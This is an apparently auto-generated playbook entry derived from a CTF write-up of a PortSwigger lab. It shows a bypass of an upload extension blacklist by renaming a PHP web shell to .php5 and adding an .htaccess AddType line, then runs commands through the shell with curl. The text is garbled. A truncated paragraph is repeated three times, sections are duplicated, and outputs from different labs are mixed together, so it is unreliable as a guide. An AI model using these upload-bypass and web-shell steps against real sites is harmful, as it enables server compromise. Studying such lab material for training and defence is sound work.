# Web shell upload via extension blacklist bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B050B6B196187FE`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via extension blacklist bypass! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via extension blacklist bypass! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Web shell upload via extension blacklist bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, curl, file

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so
AddType application/x-httpd-php .php
...
AddType application/x-httpd-php .php5
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2]
└─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id"
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2]
└─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id"

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so
AddType application/x-httpd-php .php
...
AddType application/x-httpd-php .php5
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2]
└─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id"
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4]
└─# echo "AddType application/x-httpd-php .php5" > .htaccess

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so
AddType application/x-httpd-php .php
...
AddType application/x-httpd-php .php5
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2]
└─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id"
uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
